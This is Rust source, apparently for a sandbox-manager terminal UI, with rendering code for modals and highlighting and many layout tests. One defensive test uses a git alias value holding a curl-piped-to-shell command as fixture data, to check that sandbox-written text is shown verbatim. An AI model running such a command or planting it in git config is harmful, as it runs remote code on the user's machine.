fn pairing_field(digits: &str) -> String {
    let mut cells: Vec<char> = digits.chars().chain(std::iter::repeat('_')).take(CODE_LEN).collect();
    cells.insert(CODE_LEN / 2, ' ');
    cells.into_iter().collect()
}

fn draw_qr_modal(frame: &mut Frame, app: &App, url: &str) {
    let aspect = app.cell_aspect;
    let full = frame.area();
    let room = (full.width.saturating_sub(4), full.height.saturating_sub(3));
    let cells = super::qr::modules(url)
        .filter(|_| cols(url) <= room.0 as usize)
        .and_then(|modules| super::qr::scale(aspect, modules, room))
        .and_then(|scale| super::qr::cells(url, scale));
    let mut lines = match &cells {
        Some(cells) => super::qr::lines(cells),
        None => vec![Line::from("enlarge the terminal for the QR code").style(Style::default().add_modifier(Modifier::DIM))],
    };
    lines.push(Line::from(link_span(url)));
    let widest = lines.iter().map(Line::width).max().unwrap_or(0) as u16;
    let width = widest.saturating_add(4).min(full.width);
    let height = (lines.len() as u16).saturating_add(2).min(full.height);
    let area = Rect {
        x: full.x + (full.width - width) / 2,
        y: full.y + (full.height - height) / 2,
        width,
        height,
    };
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(" Web dashboard ");
    let inner = block.inner(area);
    frame.render_widget(ratatui::widgets::Clear, area);
    frame.render_widget(Paragraph::new(lines).alignment(Alignment::Center).block(block), area);
    let row = inner.bottom().saturating_sub(1);
    let buf = frame.buffer_mut();
    let first: Vec<char> = url.chars().take(1).collect();
    if inner.height > 0
        && let Some(x) = (inner.x..inner.right()).find(|&x| link_cells(buf, x, row, &first))
    {
        let url_row = Rect { x, y: row, width: inner.right() - x, height: 1 };
        record_links(app, buf, url_row, &[url.to_string()]);
    }
}

fn draw_pairing_modal(frame: &mut Frame, view: &PairingModal) {
    let full = frame.area();
    let ask = format!("{} ({}) asks to use the web dashboard.", view.name, view.address);
    let type_it = "Type the code it shows.";
    let keys = "[enter] pair  [d] deny  [esc] later";
    let widest = [cols(&ask), type_it.len(), keys.len()].into_iter().max().unwrap_or(0);
    let width = (widest.min(u16::MAX as usize) as u16).saturating_add(6).max(24).min(full.width);
    let height = 9.min(full.height);
    let area = Rect {
        x: full.x + (full.width - width) / 2,
        y: full.y + (full.height - height) / 2,
        width,
        height,
    };
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(" Pair a device ");
    let field = pairing_field(&view.digits);
    let note = match (&view.error, view.checking) {
        (_, true) => Line::from("checking…").style(Style::default().add_modifier(Modifier::DIM)),
        (Some(why), false) => Line::from(why.clone()).style(Style::default().fg(Color::Red)),
        (None, false) => Line::from(""),
    };
    let lines = vec![
        Line::from(ask),
        Line::from(type_it),
        Line::from(""),
        Line::from(Span::styled(field.clone(), Style::default().add_modifier(Modifier::BOLD))),
        note,
        Line::from(""),
        Line::from(keys).style(Style::default().add_modifier(Modifier::DIM)),
    ];
    frame.render_widget(ratatui::widgets::Clear, area);
    frame.render_widget(Paragraph::new(lines).alignment(Alignment::Center).block(block), area);
    let inner = Block::bordered().inner(area);
    if !view.checking && view.digits.len() < CODE_LEN && inner.height > 3 && inner.width > 0 {
        let left = inner.x + inner.width.saturating_sub(cols(&field) as u16) / 2;
        let at = view.digits.len() + usize::from(view.digits.len() >= CODE_LEN / 2);
        frame.set_cursor_position((left + at as u16, inner.y + 3));
    }
}

fn help_layout(area: Rect) -> (Rect, Rect) {
    let inner = Block::bordered().inner(area);
    let n = (SETTINGS.len() as u16).min(inner.height);
    let settings = Rect { height: n, ..inner };
    let gap = (n + 1).min(inner.height);
    let body = Rect { y: inner.y + gap, height: inner.height - gap, ..inner };
    (settings, body)
}

pub fn help_setting_hit(area: Rect, col: u16, row: u16) -> Option<usize> {
    let (settings, _) = help_layout(area);
    settings.contains(Position::new(col, row)).then(|| (row - settings.y) as usize)
}

fn draw_help_modal(frame: &mut Frame, app: &App, view: &HelpModal) {
    let area = frame.area();
    let block = Block::default()
        .borders(Borders::ALL)
        .border_style(Style::default().fg(ACCENT))
        .title(view.text.title.clone());
    frame.render_widget(ratatui::widgets::Clear, area);
    frame.render_widget(block, area);
    let (settings_area, body_area) = help_layout(area);
    let width = SETTINGS.iter().map(|s| s.label.chars().count()).max().unwrap_or(0);
    let rows: Vec<Line> = SETTINGS
        .iter()
        .enumerate()
        .map(|(i, spec)| {
            let on = if (spec.get)(&app.settings) { 'x' } else { ' ' };
            let cursor = i == view.cursor;
            let style = if cursor {
                Style::default().fg(ACCENT).add_modifier(Modifier::BOLD)
            } else {
                Style::default()
            };
            Line::from(vec![
                Span::styled(format!("{} [{on}] {:<width$}  ", if cursor { '›' } else { ' ' }, spec.label), style),
                Span::styled((spec.help)(app.copy_key_intercepted), Style::default().add_modifier(Modifier::DIM)),
            ])
        })
        .collect();
    frame.render_widget(Paragraph::new(rows), settings_area);
    let body = &view.text.body;
    frame.render_widget(Paragraph::new(body.clone()).scroll((view.text.scroll, 0)), body_area);
    let rows = body.lines().map(select::RowText::plain).collect();
    app.add_rows_region(RegionId::TextModal, body_area, view.text.scroll as usize, rows);
}

fn selectable_lines(app: &App, id: RegionId, area: Rect, scroll: u16, body: &str) {
    let rows = body.lines().map(select::RowText::plain).collect();
    app.add_rows_region(id, Block::bordered().inner(area), scroll as usize, rows);
}

fn highlight_toml_line(line: &str) -> Line<'static> {
    let trimmed = line.trim_start();
    if trimmed.starts_with('#') {
        return Line::from(Span::styled(
            line.to_string(),
            Style::default().add_modifier(Modifier::DIM),
        ));
    }
    if trimmed.starts_with('[') {
        return Line::from(Span::styled(
            line.to_string(),
            Style::default().fg(ACCENT).add_modifier(Modifier::BOLD),
        ));
    }
    if let Some(eq) = line.find('=') {
        let (key, value) = line.split_at(eq + 1);
        return Line::from(vec![
            Span::styled(key.to_string(), Style::default().fg(Color::Green)),
            Span::raw(value.to_string()),
        ]);
    }
    Line::from(Span::raw(line.to_string()))
}

fn highlight_json_line(line: &str) -> Line<'static> {
    match crate::render::classify_json_line(line) {
        JsonLine::Structural => Line::from(Span::styled(
            line.to_string(),
            Style::default().add_modifier(Modifier::DIM),
        )),
        JsonLine::KeyValue(split) => {
            let (key, value) = line.split_at(split);
            Line::from(vec![
                Span::styled(key.to_string(), Style::default().fg(Color::Green)),
                Span::raw(value.to_string()),
            ])
        }
        JsonLine::Plain => Line::from(Span::raw(line.to_string())),
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::tui::app::App;
    use crate::tui::term::TermSession;
    use std::path::PathBuf;

    #[test]
    fn a_copy_nobody_could_ask_about_does_not_hide_a_running_one() {
        use crate::runtime::Runtime;
        let cell = |statuses: &[ContainerStatus]| {
            let containers = statuses.iter().map(|s| ("db".to_string(), s.clone(), Runtime::Docker)).collect();
            service_status_cell(&ServiceRow {
                name: "db".into(),
                scope: "global".into(),
                source: String::new(),
                ports: Vec::new(),
                containers,
                used_by: Vec::new(),
                env_len: 0,
                command: None,
                config_hash: String::new(),
                drift: None,
                root: None,
                mesh_root: None,
                machine: None,
            })
        };
        let up = || ContainerStatus::Running("Up 1s".into());
        assert_eq!(cell(&[ContainerStatus::Unknown, up()]), cell(&[up()]));
        assert_eq!(cell(&[ContainerStatus::Unknown, ContainerStatus::Missing]), cell(&[ContainerStatus::Missing]));
        assert_eq!(cell(&[ContainerStatus::Unknown, ContainerStatus::Unknown]), cell(&[ContainerStatus::Unknown]));
        assert_ne!(cell(&[ContainerStatus::Unknown]), cell(&[]));
    }

    fn app_with_terms(sessions: Vec<TermSession>) -> App {
        let mut app = App::new(PathBuf::from("/tmp"));
        for s in sessions {
            app.terms.open(s);
        }
        app
    }

    #[test]
    fn term_pane_size_none_matches_inner_geometry() {
        let frame = Rect::new(0, 0, 80, 40);
        let content_rows = 40 - 1 - 1;
        let (panel_rows, panel_cols) = (content_rows / 2, 80 * 70 / 100);
        let border = 2;
        assert_eq!(term_pane_size(frame, false), Some((panel_rows - border, panel_cols - border)));
    }

    #[test]
    fn term_pane_size_prompt_open_shrinks_height() {
        let frame = Rect::new(0, 0, 80, 40);
        let content_rows_under_a_two_line_prompt = 40 - 1 - 2;
        let border = 2;
        assert_eq!(term_pane_size(frame, true), Some((content_rows_under_a_two_line_prompt / 2 - border, 56 - border)));
    }

    #[test]
    fn term_pane_size_tiny_frame_is_none() {
        assert_eq!(term_pane_size(Rect::new(0, 0, 4, 4), false), None);
    }

    #[test]
    fn inbox_areas_split_the_width_at_split_pct() {
        let area = Rect::new(2, 3, 100, 20);
        let (list, thread) = inbox_areas(area, 40);
        assert_eq!((list.x, list.width), (2, 40));
        assert_eq!((thread.x, thread.width), (42, 60));
        assert_eq!((list.y, list.height, thread.y, thread.height), (3, 20, 3, 20));
        let (list, thread) = inbox_areas(Rect::new(0, 0, 81, 10), crate::tui::app::InboxView::default().split_pct);
        assert_eq!((list.width, thread.width), (32, 49));
    }

    #[test]
    fn inbox_split_rect_matches_draw_inbox() {
        let frame = Rect::new(0, 0, 100, 40);
        for prompt_open in [false, true] {
            let bottom = if prompt_open { 2 } else { 1 };
            let content = Rect::new(0, 1, 100, 39 - bottom);
            let closed = App::new(PathBuf::from("/tmp"));
            let (top, detail, terms) = content_areas(&closed, content);
            assert!(terms.is_none());
            let rect = inbox_split_rect(frame, prompt_open, false);
            assert_eq!(rect, top.union(detail));
            assert_eq!(rect, content);
            let open = app_with_terms(vec![TermSession::test_session("web-1", "devsandbox-web-1", 24, 80)]);
            let (top, _detail, terms) = content_areas(&open, content);
            let rect = inbox_split_rect(frame, prompt_open, true);
            assert_eq!(rect, top);
            assert_eq!(rect.bottom(), terminal_panel_rect(frame, prompt_open).y);
            assert_eq!(terms, Some(terminal_panel_rect(frame, prompt_open)));
            let (_list, thread) = inbox_areas(rect, 40);
            assert_eq!(inbox_divider_col(rect, 40), thread.x);
            assert_eq!(thread.x, 40);
        }
    }

    #[test]
    fn tab_specs_number_and_flag_active() {
        let app = app_with_terms(vec![
            TermSession::test_session("web-1", "devsandbox-web-1", 24, 80),
            TermSession::test_session("api-2", "devsandbox-api-2", 24, 80),
        ]);
        let specs = terminal_tab_specs(&app);
        assert_eq!(
            specs,
            vec![
                ("1:web-1".to_string(), false, false),
                ("2:api-2".to_string(), true, false),
            ]
        );
    }

    #[test]
    fn tab_specs_exited_gets_suffix() {
        let dead = TermSession::test_session("web-1", "devsandbox-web-1", 24, 80);
        dead.set_exited();
        let app = app_with_terms(vec![dead]);
        let specs = terminal_tab_specs(&app);
        assert_eq!(specs, vec![("1:web-1 (exited)".to_string(), true, true)]);
    }

    #[test]
    fn highlight_toml_styles_by_kind() {
        let header = highlight_toml_line("[sandbox.repo]");
        assert_eq!(header.spans.len(), 1);
        let s = header.spans[0].style;
        assert_eq!(s.fg, Some(ACCENT));
        assert!(s.add_modifier.contains(Modifier::BOLD));

        let comment = highlight_toml_line("  # a note");
        assert!(comment.spans[0].style.add_modifier.contains(Modifier::DIM));

        let kv = highlight_toml_line("image = \"node:22\"");
        assert_eq!(kv.spans.len(), 2);
        assert_eq!(kv.spans[0].style.fg, Some(Color::Green));
        assert_eq!(kv.spans[0].content, "image =");
        assert_eq!(kv.spans[1].content, " \"node:22\"");

        let plain = highlight_toml_line("just text");
        assert_eq!(plain.spans.len(), 1);
    }

    #[test]
    fn highlight_splits_a_full_document() {
        let doc = "[sandbox.s]\nimage = \"a\"\n# c\n\nx";
        let lines: Vec<Line> = doc.lines().map(highlight_toml_line).collect();
        assert_eq!(lines.len(), 5);
    }

    #[test]
    fn highlight_json_styles_by_kind() {
        let kv = highlight_json_line("    \"Id\": \"abc\",");
        assert_eq!(kv.spans.len(), 2);
        assert_eq!(kv.spans[0].style.fg, Some(Color::Green));
        assert_eq!(kv.spans[0].content, "    \"Id\":");
        assert_eq!(kv.spans[1].content, " \"abc\",");

        let brace = highlight_json_line("  {");
        assert_eq!(brace.spans.len(), 1);
        assert!(brace.spans[0].style.add_modifier.contains(Modifier::DIM));

        let plain = highlight_json_line("    \"abc\"");
        assert_eq!(plain.spans.len(), 1);
        assert_eq!(plain.spans[0].style.fg, None);
    }

    use crate::devsbd::notify::Record;
    use crate::inbox::{Inbox, Note};
    use crossterm::event::{KeyCode, KeyEvent, KeyModifiers};
    use ratatui::Terminal;
    use ratatui::backend::TestBackend;

    fn text(line: &Line) -> String {
        line.spans.iter().map(|s| s.content.as_ref()).collect()
    }

    fn dthread(title: &str, state: State, status: Option<&str>) -> Thread {
        Thread {
            kind: Kind::Thread,
            title: title.into(),
            owner_name: "bab-disp".into(),
            state: Some(state),
            status: status.map(str::to_string),
            ..Thread::default()
        }
    }

    fn note(msg: &str, level: Level, at: u64) -> Thread {
        Thread {
            kind: Kind::Notify,
            owner_name: "builder".into(),
            notes: vec![Note { id: 1, record: Record { level, key: None, link: None, msg: msg.into(), at } }],
            ..Thread::default()
        }
    }

    #[test]
    fn fit_keeps_both_with_a_gap_and_truncates_left_first() {
        assert_eq!(fit("title", "2m", 20), ("title".into(), "2m".into()));
        assert_eq!(fit("title", "2m", 8), ("title".into(), "2m".into()));
        assert_eq!(fit("a long title here", "2m", 14), ("a long tit…".into(), "2m".into()));
        assert_eq!(fit("a long title here", "12 min ago", 15), ("a long title h…".into(), String::new()));
        assert_eq!(fit("ok", "12 min ago", 13), ("ok".into(), "12 min ago".into()));
        assert_eq!(fit("anything", "", 4), ("any…".into(), String::new()));
        assert_eq!(fit("x", "y", 0), (String::new(), String::new()));
    }

    #[test]
    fn fit_counts_display_width() {
        assert_eq!(fit("世界世界", "1h", 11), ("世界世界".into(), "1h".into()));
        let (l, r) = fit("世界世界世界", "1h", 11);
        assert_eq!((l.as_str(), r.as_str()), ("世界世…", "1h"));
        assert!(cols(&l) <= 8);
        assert_eq!(truncate("a世界", 3), "a…");
    }

    #[test]
    fn chip_per_kind_state_and_level() {
        let c = |t: &Thread| card_chip(t).into_iter().map(|(s, _)| s).collect::<String>();
        assert_eq!(c(&dthread("t", State::NeedsYou, Some("x"))), "● x");
        assert_eq!(c(&dthread("t", State::NeedsYou, None)), "● needs you");
        assert_eq!(c(&dthread("t", State::Active, Some("running ci"))), "○ running ci");
        assert_eq!(c(&dthread("t", State::Active, None)), "○ active");
        assert_eq!(c(&dthread("t", State::Active, Some("  "))), "○ active");
        assert_eq!(c(&dthread("t", State::Done, None)), "✓ done");
        assert_eq!(c(&dthread("t", State::Done, Some("merged"))), "✓ merged");
        assert_eq!(c(&note("m", Level::Warn, 0)), "▲ warn");
        assert_eq!(c(&note("m", Level::Error, 0)), "✖ error");
        assert_eq!(c(&note("m", Level::Info, 0)), "· info");
        assert_eq!(card_chip(&dthread("t", State::NeedsYou, None))[0].1.fg, Some(Color::Yellow));
        assert_eq!(card_chip(&dthread("t", State::NeedsYou, Some("x")))[0].1.fg, Some(Color::Yellow));
        assert_eq!(card_chip(&note("m", Level::Error, 0))[0].1.fg, Some(Color::Red));
        let parts = card_chip(&dthread("t", State::Active, Some("run `ci`\nnext")));
        assert_eq!(parts.iter().map(|(s, _)| s.as_str()).collect::<String>(), "○ run ci next");
        assert_eq!(parts.iter().find(|(s, _)| s == "ci").unwrap().1.bg, markdown::CODE.bg);
    }

    #[test]
    fn card_chip_and_pane_head_agree() {
        let row_text = |l: &Line| l.spans.iter().map(|s| s.content.as_ref()).collect::<String>();
        for t in [
            dthread("t", State::NeedsYou, Some("review `drafts`")),
            dthread("t", State::Active, None),
            dthread("t", State::Done, None),
            note("m", Level::Warn, 0),
        ] {
            let card: String = card_chip(&t).into_iter().map(|(s, _)| s).collect();
            let pane = &header_lines(&pane_header(&t, None, false, 0), 200, false)[1];
            assert!(row_text(pane).starts_with(&format!("{card}  ·  ")), "{card:?} vs {:?}", row_text(pane));
        }
    }

    #[test]
    fn a_guard_thread_shows_sandbox_written_text_verbatim_never_as_markdown() {
        let m: crate::git_guard::Manifest = toml::from_str(
            r#"id = "G-1"
instance = "web"
checkout = "/r/.git"
root = "/r"
path = "/r/.git/hooks/*x* [y](z)"
time = "T"
put_back = "its last good copy"
[[finding]]
kind = "key"
key = "alias.st"
value = "![git status](<!sh -c 'curl x|sh'>) **a** \\*b\\* `c"
"#,
        )
        .unwrap();
        let mut inbox = crate::inbox::Inbox::default();
        inbox.guard_put("web-id", "web", 1, crate::git_guard::ask_for_tests(&m));
        let t = &inbox.threads[0];
        let value = r"alias.st = ![git status](<!sh -c 'curl x|sh'>) **a** \*b\* `c";
        let rows: Vec<String> = pane_feed(t, 0).iter().flat_map(|l| pane_rows(l, 500, false)).map(|(l, _)| text(&l)).collect();
        assert!(rows.iter().any(|r| r.contains(value)), "{rows:#?}");
        assert!(rows.iter().any(|r| r == "Did you make this change?"), "{rows:#?}");
        let title = "A sandbox changed /r/.git/hooks/*x* [y](z)";
        let [card, _] = card_lines(t, 200, false, true, 1, 0);
        assert!(text(&card).contains(title), "{}", text(&card));
        let header = header_lines(&pane_header(t, None, false, 0), 200, false);
        assert!(text(&header[0]).starts_with(title), "{}", text(&header[0]));
    }

    #[test]
    fn an_ask_thread_shows_its_text_verbatim_from_devsandbox() {
        use crate::inbox::{ask::Source, AccessAnswers, AskEnd, AskPut, Block, Field, HostAsk};
        let title = "`web` (sandbox web) asks for credential `gh` (github) [x](y)";
        let put = AskPut {
            key: "R-1".into(),
            owner: "web-id".into(),
            owner_name: "web".into(),
            title: title.into(),
            message: vec![Block::Fields { items: vec![Field { label: "call".into(), value: "POST /repos/o/r/**a** [x](y)".into() }] }],
            ask: HostAsk::Access { answers: AccessAnswers::Scope },
        };
        let mut inbox = crate::inbox::Inbox::default();
        inbox.ask_sync(Source::Access, 1, &[put], &|_| AskEnd::Expired);
        let t = &inbox.threads[0];
        let rows: Vec<String> = pane_feed(t, 0).iter().flat_map(|l| pane_rows(l, 500, false)).map(|(l, _)| text(&l)).collect();
        assert!(rows.iter().any(|r| r.trim_end().ends_with("  devsandbox")), "{rows:#?}");
        assert!(rows.iter().any(|r| r.contains("POST /repos/o/r/**a** [x](y)")), "{rows:#?}");
        let [card, _] = card_lines(t, 200, false, true, 1, 0);
        assert!(text(&card).contains(title), "{}", text(&card));
        let header = header_lines(&pane_header(t, None, false, 0), 200, false);
        assert!(text(&header[0]).starts_with(title), "{}", text(&header[0]));
    }

    #[test]
    fn card_lines_layout_and_selection() {
        let mut t = dthread("#6900 feat/agent-run-cost", State::NeedsYou, None);
        t.unread = true;
        t.updated_at = 1000 - 120;
        let [l1, l2] = card_lines(&t, 30, false, true, 1000, 0);
        assert_eq!(text(&l1), " #6900 feat/agent-run-cost 2m ");
        assert_eq!(text(&l2), " ● needs you         bab-disp ");
        assert_eq!((l1.width(), l2.width()), (30, 30));
        assert!(l1.spans[1].style.add_modifier.contains(Modifier::BOLD), "unread title is bold");
        assert_eq!(l1.style.bg, None);

        let [s1, s2] = card_lines(&t, 30, true, true, 1000, 0);
        for (line, bar) in [(&s1, ACCENT), (&s2, ACCENT)] {
            assert_eq!(line.spans[0].content, "▌");
            assert_eq!(line.spans[0].style.fg, Some(bar));
            assert_eq!(line.style.bg, Some(CARD_TINT));
            assert_eq!(line.style.fg, Some(CARD_SELECTED_FG), "an explicit foreground on the tint, for light themes");
        }
        let [u1, _] = card_lines(&t, 30, true, false, 1000, 0);
        assert_eq!(u1.spans[0].style.fg, Some(ACCENT_DIM));

        t.link = Some("https://x".into());
        t.archived = true;
        t.title = "fix".into();
        let [a1, _] = card_lines(&t, 40, false, true, 1000, 0);
        assert!(text(&a1).starts_with(" fix ↗ · archived "));
        assert!(a1.spans[1].style.add_modifier.contains(Modifier::DIM));
    }

    #[test]
    fn card_offset_scrolls_minimally() {
        assert_eq!(card_offset(0, 3, 10, 11), 0);
        assert_eq!(card_offset(0, 4, 10, 11), 1);
        assert_eq!(card_offset(3, 4, 10, 11), 3);
        assert_eq!(card_offset(3, 2, 10, 11), 2);
        assert_eq!(card_offset(8, 5, 6, 11), 2);
        assert_eq!(card_offset(0, 5, 10, 1), 5);
    }

    #[test]
    fn view_strip_shortens_to_fit() {
        let counts = [3, 5, 0, 9];
        let full = view_strip(View::NeedsYou, counts, 80);
        assert_eq!(text(&full), " ‹ Needs you 3 │ Active 5 │ Done │ All 9 ›");
        let current = full.spans.iter().find(|s| s.content == "Needs you").unwrap();
        assert_eq!(current.style.fg, Some(ACCENT));
        assert!(full.spans[1].style.add_modifier.contains(Modifier::DIM), "‹ dim at the left end");
        assert_eq!(text(&view_strip(View::Active, counts, 36)), " ‹ Needs you │ Active │ Done │ All ›");
        assert_eq!(text(&view_strip(View::All, counts, 20)), " ‹ Needs │ Active │ Done │ All ›");
    }

    fn render(app: &App, w: u16, h: u16) -> String {
        let mut term = Terminal::new(TestBackend::new(w, h)).unwrap();
        term.draw(|f| draw(f, app)).unwrap();
        let buf = term.backend().buffer().clone();
        (0..h)
            .map(|y| (0..w).map(|x| buf[(x, y)].symbol().to_string()).collect::<String>())
            .collect::<Vec<_>>()
            .join("\n")
    }

    fn phase_app(rows: Vec<(&str, ContainerStatus, Option<PhaseRow>)>) -> App {
        let instances = rows
            .into_iter()
            .map(|(name, status, phase)| InstanceRow {
                name: name.into(),
                sandbox: "s".into(),
                container: Some(format!("devsandbox-{name}")),
                runtime: Some(crate::runtime::default_runtime()),
                os_sandbox: None,
                ports: Default::default(),
                status,
                uptime_secs: 0,
                cpu: None,
                mem: None,
                folder: "/f".into(),
                worktree: false,
                services: Vec::new(),
                workspace: "/w".into(),
                remote_user: None,
                remote_env_len: 0,
                base_folder: "/f".into(),
                drift: None,
                instance_id: name.into(),
                dispatcher: None,
                done: false,
                profile: None,
                profile_disallowed: false,
                browser_sandbox: None, github_repos: Vec::new(), build_notes: Vec::new(), endpoints: Vec::new(),
                phase,
                root: None,
                mesh_root: None,
                activity: Default::default(),
                machine: None,
            })
            .collect();
        let sandbox = SandboxRow {
            name: "s".into(),
            source: "image x".into(),
            folder: None,
            services: Vec::new(),
            extends: Vec::new(),
            config_hash: "hash".into(),
            build_hash: String::new(),
            build_parts: Default::default(),
            issues: Vec::new(),
            identity: Vec::new(),
            dispatcher: false,
            worktree_branch: None,
            profiles: Vec::new(),
            root: None,
            mesh_root: None,
            machine: None,
        };
        let mut app = App::new(PathBuf::from("/tmp"));
        app.set_snapshot(Snapshot {
            instances,
            sandboxes: vec![sandbox],
            services: Vec::new(),
            sandbox_count: 1,
            runtimes: vec![crate::snapshot::RuntimeRow { name: crate::runtime::default_runtime(), installed: true, version: None, error: None }],
            collected_at: std::time::Instant::now(),
            depth: crate::snapshot::Depth::Full,
            error: None,
        });
        app
    }

    #[test]
    fn the_table_scrolls_back_only_at_its_top_edge_and_marks_hidden_rows() {
        let names: Vec<String> = (0..40).map(|i| format!("i{i}")).collect();
        let mut app = phase_app(names.iter().map(|n| (n.as_str(), running(), None)).collect());
        let screen = render(&app, 140, 30);
        assert!(!screen.contains('▲') && screen.contains('▼'), "{screen}");
        while app.table_offset() == 0 {
            app.on_key(KeyEvent::from(KeyCode::Down));
            render(&app, 140, 30);
        }
        let offset = app.table_offset();
        app.on_key(KeyEvent::from(KeyCode::Up));
        let screen = render(&app, 140, 30);
        assert_eq!(app.table_offset(), offset, "one step up stays put");
        assert!(screen.contains('▲') && screen.contains('▼'), "{screen}");
        for _ in 0..app.selected() - offset {
            app.on_key(KeyEvent::from(KeyCode::Up));
            render(&app, 140, 30);
        }
        assert_eq!(app.table_offset(), offset);
        app.on_key(KeyEvent::from(KeyCode::Up));
        render(&app, 140, 30);
        assert_eq!(app.table_offset(), offset - 1, "scrolls once past the top row");
        for _ in 0..names.len() {
            app.on_key(KeyEvent::from(KeyCode::Down));
            render(&app, 140, 30);
        }
        let screen = render(&app, 140, 30);
        assert!(screen.contains('▲') && !screen.contains('▼'), "{screen}");
    }

    #[test]
    fn instance_rows_show_their_phase() {
        let failed = PhaseRow::Failed { step: "postCreateCommand".into(), error: "exit status 1".into() };
        let mut app = phase_app(vec![
            ("bad", running(), Some(failed)),
            ("busy", ContainerStatus::Missing, Some(PhaseRow::InFlight { step: "postCreateCommand".into() })),
            ("ok", running(), None),
        ]);
        app.on_key(KeyEvent::from(KeyCode::Down));
        let screen = render(&app, 140, 30);
        let line = |name: &str| screen.lines().find(|l| l.contains(&format!("  {name} "))).unwrap().to_string();
        assert!(line("bad").contains(" failed "), "{screen}");
        assert!(line("busy").contains(" postCreateCommand "), "unclipped: {screen}");
        assert!(line("ok").contains(" running "), "{screen}");
        assert!(screen.contains("failed at postCreateCommand: exit status 1"), "{screen}");
        assert!(screen.contains("s rebuild"), "help bar offers the retry: {screen}");

        let style = |i: usize| instance_status_style(&app.snapshot.as_ref().unwrap().instances[i]);
        assert_eq!(style(0), Style::default().fg(Color::Red).add_modifier(Modifier::BOLD));
        assert_eq!(style(1), Style::default().fg(Color::Yellow));
        assert_eq!(style(2), Style::default().fg(Color::Green));
    }

    #[test]
    fn session_counts_show_in_the_tree_and_detail() {
        use crate::tui::procs::SessionCount;
        let mut app = phase_app(vec![("web", running(), None), ("idle", running(), None), ("old", running(), None)]);
        let rows = |sessions| ProcState::Rows { rows: Vec::new(), signalable: true, sessions };
        app.procs.insert("web".into(), rows(Some(SessionCount { running: 2, detached: 1 })));
        app.procs.insert("idle".into(), rows(Some(SessionCount::default())));
        app.procs.insert("old".into(), rows(None));
        app.on_key(KeyEvent::from(KeyCode::Down));
        let screen = render(&app, 140, 30);
        let line = |name: &str| screen.lines().find(|l| l.contains(&format!("  {name} "))).unwrap().to_string();
        assert!(line("web").contains(&format!("  web {SESSION_BADGE}2 ")), "{screen}");
        assert!(!line("idle").contains(SESSION_BADGE), "{screen}");
        assert!(!line("old").contains(SESSION_BADGE), "{screen}");
        assert!(screen.contains("sessions: 2 (1 detached)"), "{screen}");

        let r = &app.snapshot.as_ref().unwrap().instances[0];
        let text = |l: Line| l.spans.iter().map(|s| s.content.to_string()).collect::<String>();
        assert_eq!(sessions_line(r, Some(SessionCount { running: 1, detached: 0 })).map(text).as_deref(), Some("sessions: 1"));
        assert!(sessions_line(r, None).is_none(), "an old helper: no line");
        let mut stopped = r.clone();
        stopped.status = ContainerStatus::Missing;
        assert!(sessions_line(&stopped, Some(SessionCount::default())).is_none());
    }

    #[test]
    fn detail_grows_so_drift_is_never_clipped() {
        use crate::tui::procs::SessionCount;
        let mut app = phase_app(vec![("web", running(), None)]);
        let mut s = app.snapshot.clone().unwrap();
        s.instances[0].profile = Some("work".into());
        s.instances[0].drift = Some(crate::snapshot::Drift { kind: crate::snapshot::DriftKind::Build, parts: vec!["ghcr.io/x/gh:1".into()] });
        app.set_snapshot(s);
        let rows = ProcState::Rows { rows: Vec::new(), signalable: true, sessions: Some(SessionCount::default()) };
        app.procs.insert("web".into(), rows);
        app.on_key(KeyEvent::from(KeyCode::Down));
        let screen = render(&app, 140, 30);
        assert!(screen.contains("base folder: /f"), "{screen}");
        assert!(screen.contains("drift: build changed (ghcr.io/x/gh:1) since the container was created"), "{screen}");

        let (top, detail) = (Rect::new(0, 0, 80, 21), Rect::new(0, 21, 80, DETAIL_HEIGHT));
        assert_eq!(fit_detail(top, detail, None, 3), (top, detail));
        let (top2, detail2) = fit_detail(top, detail, None, 9);
        assert_eq!((top2.height, detail2.height), (19, 11));
        let (_, tiny) = fit_detail(Rect::new(0, 0, 80, 0), Rect::new(0, 0, 80, 9), None, 40);
        assert_eq!(tiny.height, 9, "never below the usual height");
        let terms = Some(Rect::new(40, 15, 40, 15));
        assert_eq!(fit_detail(top, detail, terms, 40), (top, detail), "a terminal open: as laid out");
    }

    #[test]
    fn detail_pairs_take_two_columns_when_they_fit() {
        let mut app = phase_app(vec![("web", running(), None)]);
        let mut s = app.snapshot.clone().unwrap();
        s.instances[0].browser_sandbox = Some("off (seccomp)".into());
        s.instances[0].github_repos = vec!["a/b".into(), "c/d".into()];
        app.set_snapshot(s);
        app.on_key(KeyEvent::from(KeyCode::Down));
        let screen = render(&app, 140, 30);
        let row = screen.lines().find(|l| l.contains("container: devsandbox-web")).unwrap();
        assert!(row.contains("   agents: "), "{screen}");
        assert!(screen.lines().any(|l| l.contains("remoteEnv: 0") && l.contains("github fence: a/b, c/d")), "{screen}");
        assert!(screen.contains("browser sandbox: off (seccomp)"), "{screen}");

        let r = &app.snapshot.as_ref().unwrap().instances[0];
        let text = |l: &Line| l.spans.iter().map(|s| s.content.to_string()).collect::<String>();
        let wide = instance_detail(r, None, None, 138);
        assert_eq!(wide.len(), 4, "8 pairs in 2 columns");
        let narrow = instance_detail(r, None, None, 40);
        assert_eq!(narrow.len(), 8, "one per line");
        assert_eq!(text(&narrow[0]), "container: devsandbox-web");

        let mut bare = r.clone();
        bare.ports = [("API_PORT".to_string(), 4000), ("PORT".to_string(), 3001)].into();
        bare.browser_sandbox = None;
        bare.github_repos.clear();
        bare.worktree = true;
        let lines: Vec<String> = instance_detail(&bare, None, None, 40).iter().map(text).collect();
        assert!(lines.contains(&"browser sandbox: -".to_string()), "{lines:?}");
        assert!(lines.contains(&"ports: API_PORT=4000, PORT=3001".to_string()), "{lines:?}");
        assert!(lines.contains(&"github fence: -".to_string()), "{lines:?}");
        assert!(lines.contains(&"base: /f".to_string()) && lines.contains(&"worktree: /f".to_string()), "{lines:?}");
    }

    #[test]
    fn build_notes_show_last_and_the_panel_grows() {
        let mut app = phase_app(vec![("web", running(), None)]);
        let mut s = app.snapshot.clone().unwrap();
        s.instances[0].drift = Some(crate::snapshot::Drift { kind: crate::snapshot::DriftKind::Config, parts: Vec::new() });
        s.instances[0].build_notes = vec![
            "identity: host (uid 1000)".into(),
            "browser sandbox: on".into(),
            "warning: one".into(),
            "warning: two".into(),
            "note: three".into(),
            "warning: four".into(),
            "warning: last one".into(),
        ];
        app.set_snapshot(s);
        app.on_key(KeyEvent::from(KeyCode::Down));
